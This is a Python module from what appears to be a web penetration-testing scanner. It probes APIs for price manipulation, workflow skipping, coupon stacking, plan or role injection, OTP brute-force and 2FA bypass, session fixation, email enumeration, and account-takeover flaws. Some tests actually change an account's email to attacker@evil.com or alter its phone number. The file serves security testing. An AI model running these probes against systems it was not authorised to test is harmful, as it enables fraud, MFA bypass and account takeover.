#!/usr/bin/env python3
"""
business_logic.py - Business Logic & Session Attack Module

Covers:
- Negative amount / integer underflow (price manipulation)
- Price parameter tampering in checkout
- Workflow step skip (multi-step flow bypass)
- Coupon / discount stacking
- Feature flag / plan tier bypass
- 2FA/MFA bypass: OTP brute-force, code reuse, flow skip, response manipulation
- Session fixation detection
- Session invalidation on logout
- Insecure cookie flags
- JWT expiry bypass
- Email enumeration via timing
- Password reset token entropy
- Account takeover via email change
- Phone number change without re-auth
"""

import requests
import time
import re
import json
import sys
import statistics
import threading
from urllib.parse import urljoin, urlparse
from typing import List, Dict, Optional, Tuple
from concurrent.futures import ThreadPoolExecutor

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []


def finding(severity, title, url, detail, evidence=""):
    f = {"module": "business_logic", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


# ─────────────────────────────────────────────────────────
# Negative Amount / Price Manipulation
# ─────────────────────────────────────────────────────────

AMOUNT_FIELDS = ["amount", "price", "total", "quantity", "qty", "cost",
                 "unit_price", "subtotal", "fee", "value", "credit",
                 "transfer_amount", "withdrawal_amount", "points"]

NEGATIVE_PAYLOADS = [-1, -100, -0.01, -99999, 0, 0.001, 0.00001]

PURCHASE_PATHS = [
    "/api/order", "/api/orders", "/api/checkout", "/api/purchase",
    "/api/buy", "/api/pay", "/api/payment", "/api/cart/checkout",
    "/api/transfer", "/api/withdraw", "/api/redeem",
    "/api/v1/orders", "/api/v2/checkout",
]


def test_negative_amounts(base_url: str, session: requests.Session):
    """Test financial endpoints for negative amount acceptance."""
    print(f"\033[1;35m[*] Negative amount / price manipulation: {base_url}\033[0m")
    for path in PURCHASE_PATHS:
        url = urljoin(base_url, path)
        try:
            # Quick probe
            probe = session.post(url, json={}, verify=False, timeout=5)
            if probe.status_code in [404, 405, 410]:
                continue
        except Exception:
            continue

        for field in AMOUNT_FIELDS[:6]:
            for value in NEGATIVE_PAYLOADS[:4]:
                try:
                    payload = {field: value, "product_id": 1, "currency": "USD"}
                    r = session.post(url, json=payload, verify=False, timeout=8)
                    body = r.text.lower()
                    if r.status_code in [200, 201]:
                        # Look for success indicators
                        if any(x in body for x in ["success", "order", "confirm",
                                                     "payment", "receipt", "credit"]):
                            finding("CRITICAL",
                                    f"Negative amount accepted: {field}={value}",
                                    url, f"POST {{{field}: {value}}} → HTTP {r.status_code}",
                                    r.text[:300])
                            break
                except Exception:
                    pass


def test_price_param_tampering(base_url: str, session: requests.Session):
    """Tamper price/total fields in checkout requests."""
    print(f"\033[1;35m[*] Price parameter tampering: {base_url}\033[0m")
    for path in PURCHASE_PATHS:
        url = urljoin(base_url, path)
        tamper_payloads = [
            {"price": 0.01, "product_id": 1, "quantity": 1},
            {"total": 0, "items": [{"id": 1, "qty": 1}]},
            {"amount": 1, "currency": "USD"},  # pennies vs dollars confusion
            {"unit_price": 0.001, "quantity": 1},
        ]
        for payload in tamper_payloads:
            try:
                r = session.post(url, json=payload, verify=False, timeout=8)
                if r.status_code in [200, 201]:
                    if any(x in r.text.lower() for x in ["order", "success", "paid", "confirm"]):
                        finding("CRITICAL", f"Price tampering accepted: {path}",
                                url, f"Payload: {payload}", r.text[:300])
                        break
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# Workflow Step Skip
# ─────────────────────────────────────────────────────────

WORKFLOW_SEQUENCES = [
    # (early steps to skip, final step to hit directly)
    (["/api/cart", "/api/shipping"], "/api/checkout/confirm"),
    (["/api/kyc/step1", "/api/kyc/step2"], "/api/kyc/complete"),
    (["/api/onboarding/step1"], "/api/onboarding/complete"),
    (["/api/subscription/plan"], "/api/subscription/activate"),
    (["/api/order/create"], "/api/order/payment/confirm"),
    (["/api/verify/email"], "/api/verify/complete"),
]


def test_workflow_skip(base_url: str, session: requests.Session):
    """Attempt to reach final workflow steps without completing earlier ones."""
    print(f"\033[1;35m[*] Workflow step skip: {base_url}\033[0m")
    for skip_steps, final_step in WORKFLOW_SEQUENCES:
        final_url = urljoin(base_url, final_step)
        # Check if final step exists and responds
        try:
            r = session.post(final_url, json={"step": "complete"},
                             verify=False, timeout=8)
            if r.status_code not in [404, 405, 410]:
                # Got a non-404 without doing any prior steps
                if r.status_code in [200, 201, 202]:
                    finding("HIGH", f"Workflow skip: reached {final_step} without prerequisites",
                            final_url,
                            f"Skipped: {', '.join(skip_steps)}",
                            r.text[:300])
                elif r.status_code not in [401, 403]:
                    finding("MEDIUM", f"Workflow endpoint reachable without prior steps: {final_step}",
                            final_url,
                            f"HTTP {r.status_code} without completing {skip_steps}",
                            r.text[:200])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Coupon / Discount Stacking
# ─────────────────────────────────────────────────────────

COUPON_PATHS = [
    "/api/coupon/apply", "/api/discount/apply", "/api/promo/apply",
    "/api/voucher/redeem", "/api/code/apply", "/api/cart/coupon",
]


def test_coupon_stacking(base_url: str, session: requests.Session,
                          test_code: str = "SAVE10"):
    """Test if the same coupon can be applied multiple times."""
    print(f"\033[1;35m[*] Coupon stacking: {base_url}\033[0m")
    for path in COUPON_PATHS:
        url = urljoin(base_url, path)
        try:
            probe = session.post(url, json={"code": test_code},
                                 verify=False, timeout=5)
            if probe.status_code in [404, 405, 410]:
                continue

            # Apply same code 5 times
            discounts = []
            for i in range(5):
                r = session.post(url, json={"code": test_code},
                                 verify=False, timeout=8)
                if r.status_code == 200:
                    # Try to extract discount value
                    discount_match = re.search(r'"discount[^"]*":\s*([0-9.]+)', r.text)
                    if discount_match:
                        discounts.append(float(discount_match.group(1)))
                    else:
                        discounts.append(1)

            if len(discounts) > 1 and sum(discounts) > discounts[0]:
                finding("HIGH", f"Coupon stacking: {test_code} applied {len(discounts)}x",
                        url,
                        f"Same coupon accepted {len(discounts)} times, total discount: {sum(discounts)}",
                        "")
            elif len(discounts) >= 3:
                finding("MEDIUM", f"No stacking protection detected for coupon endpoint",
                        url, f"Code accepted {len(discounts)}/5 attempts without blocking", "")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Feature Flag / Plan Tier Bypass
# ─────────────────────────────────────────────────────────

PLAN_FIELDS = [
    {"plan": "enterprise"}, {"plan": "premium"}, {"tier": "pro"},
    {"subscription": "enterprise"}, {"account_type": "premium"},
    {"is_premium": True}, {"features": ["all"]},
    {"role": "admin"}, {"permissions": ["*"]},
]

PREMIUM_PATHS = [
    "/api/features/premium", "/api/export", "/api/report/advanced",
    "/api/analytics", "/api/bulk", "/api/team", "/api/api-key",
]


def test_plan_bypass(base_url: str, session: requests.Session):
    """Attempt to inject plan/tier fields to access premium features."""
    print(f"\033[1;35m[*] Feature flag / plan bypass: {base_url}\033[0m")
    # Test injecting plan in various endpoints
    for path in PREMIUM_PATHS:
        url = urljoin(base_url, path)
        for extra_fields in PLAN_FIELDS:
            try:
                r = session.post(url, json=extra_fields, verify=False, timeout=8)
                if r.status_code == 200 and len(r.text) > 50:
                    finding("HIGH", f"Plan bypass: {path} accepted with {extra_fields}",
                            url, f"POST {extra_fields} → 200", r.text[:300])
                    break
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# 2FA / MFA Bypass
# ─────────────────────────────────────────────────────────

MFA_PATHS = [
    "/api/auth/2fa", "/api/auth/otp", "/api/auth/mfa",
    "/api/2fa/verify", "/api/otp/verify", "/api/mfa/verify",
    "/api/auth/totp", "/api/verify/otp",
]

BACKUP_CODE_PATHS = [
    "/api/auth/backup-code", "/api/auth/recovery-code",
    "/api/2fa/backup", "/api/mfa/backup",
]


def test_otp_bruteforce(base_url: str, session: requests.Session,
                         partial_session_token: str = None):
    """Test OTP endpoints for missing lockout (rate limit bypass)."""
    print(f"\033[1;35m[*] OTP brute-force (no lockout): {base_url}\033[0m")
    headers = {}
    if partial_session_token:
        headers["Authorization"] = f"Bearer {partial_session_token}"

    for path in MFA_PATHS:
        url = urljoin(base_url, path)
        try:
            probe = session.post(url, json={"code": "000000"}, headers=headers,
                                 verify=False, timeout=5)
            if probe.status_code in [404, 405, 410]:
                continue
        except Exception:
            continue

        # Try 20 codes without rotating IP — check for lockout
        blocked = False
        for i in range(20):
            test_code = str(i * 50000).zfill(6)[:6]
            try:
                r = session.post(url, json={"code": test_code, "otp": test_code},
                                 headers=headers, verify=False, timeout=5)
                if r.status_code in [429, 423, 403]:
                    blocked = True
                    print(f"   Rate limit hit after {i} attempts (good)")
                    break
                if r.status_code == 200 and "token" in r.text.lower():
                    finding("CRITICAL", f"OTP brute-force succeeded: code={test_code}",
                            url, f"Code {test_code} worked after {i} attempts", r.text[:200])
                    break
            except Exception:
                break

        if not blocked:
            finding("HIGH", f"No OTP rate limiting / lockout at {path}",
                    url, "20 sequential OTP guesses without lockout", "")


def test_otp_reuse(base_url: str, session: requests.Session,
                   valid_otp: str = None, partial_token: str = None):
    """Test if a valid OTP can be reused within the validity window."""
    if not valid_otp:
        return  # Need a valid OTP to test
    headers = {"Authorization": f"Bearer {partial_token}"} if partial_token else {}
    for path in MFA_PATHS:
        url = urljoin(base_url, path)
        for _ in range(2):
            try:
                r = session.post(url, json={"code": valid_otp},
                                 headers=headers, verify=False, timeout=8)
                if r.status_code == 200:
                    finding("HIGH", "OTP reuse accepted within validity window",
                            url, f"Code {valid_otp} accepted on second submission", r.text[:200])
            except Exception:
                pass


def test_2fa_flow_skip(base_url: str, session: requests.Session,
                        pre_2fa_token: str = None):
    """Test if post-2FA endpoints are reachable with only the pre-2FA token."""
    if not pre_2fa_token:
        return
    post_2fa_paths = [
        "/api/user/profile", "/api/account", "/api/dashboard",
        "/api/wallet", "/api/transactions",
    ]
    test_session = requests.Session()
    test_session.headers["Authorization"] = f"Bearer {pre_2fa_token}"

    for path in post_2fa_paths:
        url = urljoin(base_url, path)
        try:
            r = test_session.get(url, verify=False, timeout=8)
            if r.status_code == 200 and len(r.text) > 50:
                finding("CRITICAL",
                        f"2FA flow skip: {path} accessible with pre-2FA token",
                        url, "Post-auth endpoint reachable without completing 2FA",
                        r.text[:300])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Session Attacks
# ─────────────────────────────────────────────────────────

def test_session_fixation(base_url: str, login_path: str = "/api/auth/login",
                           creds: dict = None):
    """Test session fixation: pre-set session ID, check if it's kept after login."""
    if creds is None:
        creds = {"username": "test", "password": "Test1234!"}
    url = urljoin(base_url, login_path)
    fixed_session = "ATTACKER_SESSION_12345"

    try:
        s = requests.Session()
        s.cookies.set("session", fixed_session)
        s.cookies.set("sessionid", fixed_session)
        s.cookies.set("PHPSESSID", fixed_session)
        r = s.post(url, json=creds, verify=False, timeout=10)

        # Check if our fixed session is still being used
        resp_cookies = {c.name: c.value for c in r.cookies}
        for name, val in resp_cookies.items():
            if val == fixed_session and "session" in name.lower():
                finding("HIGH", "Session fixation: pre-login session ID accepted post-login",
                        url, f"Cookie {name}={fixed_session} not rotated on auth",
                        str(resp_cookies))
    except Exception:
        pass


def test_session_invalidation(base_url: str, session: requests.Session,
                               logout_path: str = "/api/auth/logout",
                               check_path: str = "/api/user/profile"):
    """Test if session token remains valid after logout."""
    # Capture the current token
    token = session.headers.get("Authorization", "")
    if not token:
        return

    logout_url = urljoin(base_url, logout_path)
    check_url = urljoin(base_url, check_path)

    try:
        # Logout
        session.post(logout_url, verify=False, timeout=8)

        # Try to reuse the old token
        r = session.get(check_url, verify=False, timeout=8)
        if r.status_code == 200 and len(r.text) > 20:
            finding("HIGH", "Session not invalidated on logout",
                    check_url, "Token still valid after /logout call",
                    r.text[:200])
    except Exception:
        pass


def audit_cookie_security(base_url: str, session: requests.Session):
    """Check Set-Cookie headers for missing security flags."""
    try:
        r = session.get(base_url, verify=False, timeout=10)
        for cookie in r.cookies:
            issues = []
            if not cookie.secure:
                issues.append("missing Secure flag")
            if cookie.has_nonstandard_attr("HttpOnly") is False or \
               "httponly" not in str(cookie).lower():
                issues.append("missing HttpOnly flag")
            same_site = cookie._rest.get("SameSite", cookie._rest.get("samesite", ""))
            if not same_site:
                issues.append("missing SameSite attribute")
            elif same_site.lower() == "none" and not cookie.secure:
                issues.append("SameSite=None without Secure")

            if issues and "session" in cookie.name.lower() or \
               "auth" in cookie.name.lower() or "token" in cookie.name.lower():
                finding("MEDIUM", f"Insecure cookie flags: {cookie.name}",
                        base_url, f"Issues: {', '.join(issues)}",
                        f"Cookie: {cookie.name}; flags checked")
    except Exception:
        pass


def test_jwt_expiry_bypass(url: str, expired_token: str, session: requests.Session):
    """Test if expired JWT is still accepted."""
    if not expired_token:
        return
    try:
        r = session.get(url, headers={"Authorization": f"Bearer {expired_token}"},
                        verify=False, timeout=8)
        if r.status_code == 200 and len(r.text) > 20:
            finding("HIGH", "JWT expiry bypass: expired token accepted",
                    url, "Server accepted a JWT past its exp claim",
                    r.text[:200])
    except Exception:
        pass


# ─────────────────────────────────────────────────────────
# Email Enumeration via Timing
# ─────────────────────────────────────────────────────────

def test_email_enumeration_timing(base_url: str, session: requests.Session,
                                   known_email: str = "admin@example.com",
                                   samples: int = 5):
    """Detect email enumeration via response time differences."""
    reset_path = "/api/auth/forgot-password"
    url = urljoin(base_url, reset_path)
    print(f"\033[1;35m[*] Email enumeration timing: {url}\033[0m")

    def measure(email):
        times = []
        for _ in range(samples):
            try:
                t0 = time.time()
                session.post(url, json={"email": email}, verify=False, timeout=10)
                times.append(time.time() - t0)
            except Exception:
                pass
        return times

    registered_times = measure(known_email)
    random_times = measure(f"nonexistent_{int(time.time())}@nowhere.invalid")

    if registered_times and random_times:
        avg_reg = statistics.mean(registered_times)
        avg_rnd = statistics.mean(random_times)
        delta_ms = abs(avg_reg - avg_rnd) * 1000

        if delta_ms > 200:
            finding("MEDIUM", f"Email enumeration via timing ({delta_ms:.0f}ms delta)",
                    url,
                    f"Registered avg: {avg_reg*1000:.0f}ms, Random avg: {avg_rnd*1000:.0f}ms",
                    f"Delta: {delta_ms:.0f}ms > 200ms threshold")

    # Also check response body differences
    try:
        r_reg = session.post(url, json={"email": known_email}, verify=False, timeout=8)
        r_rnd = session.post(url, json={"email": f"nope_{int(time.time())}@nowhere.invalid"},
                              verify=False, timeout=8)
        if r_reg.text != r_rnd.text:
            finding("MEDIUM", "Email enumeration via response body difference",
                    url,
                    "Different responses for registered vs non-registered email",
                    f"Registered: {r_reg.text[:100]} | Random: {r_rnd.text[:100]}")
    except Exception:
        pass


# ─────────────────────────────────────────────────────────
# Password Reset Token Entropy Check
# ─────────────────────────────────────────────────────────

def test_reset_token_entropy(base_url: str, session: requests.Session, count: int = 5):
    """Request multiple reset tokens and check for sequential/low-entropy patterns."""
    reset_path = "/api/auth/forgot-password"
    url = urljoin(base_url, reset_path)

    tokens = []
    for i in range(count):
        email = f"testentropy{i}@example.com"
        try:
            r = session.post(url, json={"email": email}, verify=False, timeout=8)
            # Extract token from response if present
            token_matches = re.findall(
                r'["\']?token["\']?\s*[:=]\s*["\']?([A-Za-z0-9\-_]{16,})["\']?',
                r.text, re.IGNORECASE
            )
            if token_matches:
                tokens.append(token_matches[0])
            # Also look for URLs with tokens
            url_tokens = re.findall(r'/reset[?/].*?([A-Za-z0-9\-_]{20,})', r.text)
            tokens.extend(url_tokens)
        except Exception:
            pass
        time.sleep(0.1)

    if len(tokens) >= 3:
        # Check for sequential patterns
        try:
            int_tokens = [int(t, 16) for t in tokens]
            diffs = [abs(int_tokens[i+1] - int_tokens[i]) for i in range(len(int_tokens)-1)]
            if all(d < 1000 for d in diffs):
                finding("HIGH", f"Reset tokens appear sequential (hex diffs < 1000)",
                        url, f"Diffs: {diffs}", f"Tokens: {tokens[:3]}")
        except Exception:
            pass

        # Check prefix commonality
        common_prefix = ""
        for i in range(min(len(t) for t in tokens)):
            if all(t[i] == tokens[0][i] for t in tokens):
                common_prefix += tokens[0][i]
            else:
                break
        if len(common_prefix) > 8:
            finding("HIGH", f"Reset tokens share long common prefix ({len(common_prefix)} chars)",
                    url, f"Common prefix: {common_prefix}", f"Tokens: {tokens[:3]}")


# ─────────────────────────────────────────────────────────
# Account Takeover via Email Change
# ─────────────────────────────────────────────────────────

def test_email_change_ato(base_url: str, session: requests.Session):
    """Check email change endpoint for session invalidation and re-auth requirements."""
    email_change_paths = [
        "/api/account/email", "/api/user/email",
        "/api/settings/email", "/api/profile/email",
    ]
    attacker_email = "attacker@evil.com"

    for path in email_change_paths:
        url = urljoin(base_url, path)
        try:
            # Try changing email without current password
            r = session.put(url, json={"email": attacker_email}, verify=False, timeout=8)
            if r.status_code not in [404, 405, 410, 500, 501, 502, 503]:
                if r.status_code in [200, 201, 202, 204]:
                    finding("HIGH",
                            f"Email change without current password confirmation: {path}",
                            url,
                            "Email changed without requiring current_password or re-auth",
                            r.text[:300])
                elif r.status_code not in [401, 403]:
                    finding("MEDIUM", f"Email change endpoint reachable: {path}",
                            url, f"HTTP {r.status_code}", r.text[:200])
        except Exception:
            pass


def test_phone_change_no_reauth(base_url: str, session: requests.Session):
    """Check if phone number can be changed without 2FA/password."""
    phone_paths = [
        "/api/account/phone", "/api/user/phone",
        "/api/settings/phone", "/api/profile/phone",
    ]
    for path in phone_paths:
        url = urljoin(base_url, path)
        try:
            r = session.put(url, json={"phone": "+15551234567"}, verify=False, timeout=8)
            if r.status_code in [200, 201, 202]:
                finding("HIGH",
                        f"Phone change without re-auth: {path}",
                        url,
                        "Phone number changed without 2FA/password verification — SIM swap risk",
                        r.text[:200])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None, known_email: str = "admin@example.com",
        pre_2fa_token: str = None, expired_token: str = None):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for target in targets:
        ok, reason = probe_reachable(session, target)
        if not ok:
            unreachable_report(__name__, target, reason)
            continue

        print(f"\n\033[1;35m[*] Business Logic → {target}\033[0m")

        test_negative_amounts(target, session)
        test_price_param_tampering(target, session)
        test_workflow_skip(target, session)
        test_coupon_stacking(target, session)
        test_plan_bypass(target, session)
        test_otp_bruteforce(target, session, pre_2fa_token)
        test_session_fixation(target)
        test_session_invalidation(target, session)
        audit_cookie_security(target, session)
        test_email_enumeration_timing(target, session, known_email)
        test_reset_token_entropy(target, session)
        test_email_change_ato(target, session)
        test_phone_change_no_reauth(target, session)

        if expired_token:
            test_jwt_expiry_bypass(target, expired_token, session)
        if pre_2fa_token:
            test_2fa_flow_skip(target, session, pre_2fa_token)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
